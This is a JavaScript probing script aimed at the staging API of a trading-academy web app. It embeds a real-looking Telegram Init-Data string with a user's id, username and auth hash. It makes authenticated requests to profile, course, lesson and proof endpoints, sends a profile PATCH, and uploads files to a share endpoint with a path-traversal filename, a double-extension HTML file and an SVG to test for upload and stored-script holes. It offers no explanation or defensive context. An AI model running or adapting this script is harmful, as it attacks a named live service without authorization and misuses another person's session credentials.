const ID = "query_id=AAGzIp0FAAAAALMinQUP8is1&user=%7B\"id\"%3A94184115%2C\"first_name\"%3A\"Andrey\"%2C\"last_name\"%3A\"\"%2C\"username\"%3A\"Andrey3160\"%2C\"language_code\"%3A\"en\"%2C\"is_premium\"%3Atrue%2C\"allows_write_to_pm\"%3Atrue%7D&auth_date=1723548093&hash=95df945b65e4ebd7f827643c449bb7c2904c2ea51e0e5c31ed914735a8f79ecf";
const H={'Init-Data':ID,'user-agent':'Mozilla/5.0','accept':'application/json'};
const B='https://academy.stage.stormtrade.dev';
async function call(tag,url,opts){try{const r=await fetch(url,opts);const t=await r.text();console.log('PROBE',tag,'STATUS',r.status,'LEN',t.length,'BODY',t.slice(0,240).replace(/\n/g,' '));}catch(e){console.log('PROBE',tag,'ERR',String(e).slice(0,120));}}
async function up(tag,filename,blob,type){try{const fd=new FormData();fd.append('file',new Blob([blob],{type:type||'text/plain'}),filename);const r=await fetch(B+'/api/v1/share',{method:'POST',headers:{'Init-Data':ID,'user-agent':'Mozilla/5.0'},body:fd});const t=await r.text();console.log('PROBE',tag,'STATUS',r.status,'LEN',t.length,'BODY',t.slice(0,240).replace(/\n/g,' '));}catch(e){console.log('PROBE',tag,'ERR',String(e).slice(0,120));}}
(async()=>{
 await call('profile',B+'/api/v1/profile',{headers:H});
 await call('courses',B+'/api/v1/courses',{headers:H});
 await call('lesson1',B+'/api/v1/lessons/1',{headers:H});
 await call('step1poll',B+'/api/v1/step/1/poll/1',{headers:H});
 await call('element',B+'/api/v1/element',{headers:H});
 await call('tonpayload',B+'/api/v1/ton-proof/payload',{headers:H});
 await call('profile_patch',B+'/api/v1/profile',{method:'PATCH',headers:{...H,'content-type':'application/json'},body:JSON.stringify({LanguageCode:'en'})});
 await up('share_txt','kuro-ping.txt','kuro-ping');
 await up('share_traversal','../kuro-ping.txt','kuro-ping');
 await up('share_doubleext','kuro-ping.png.html','<html><body>ping</body></html>','text/html');
 await up('share_svg','kuro-ping.svg','<svg xmlns="http://www.w3.org/2000/svg"><text>ping</text></svg>','image/svg+xml');
})();
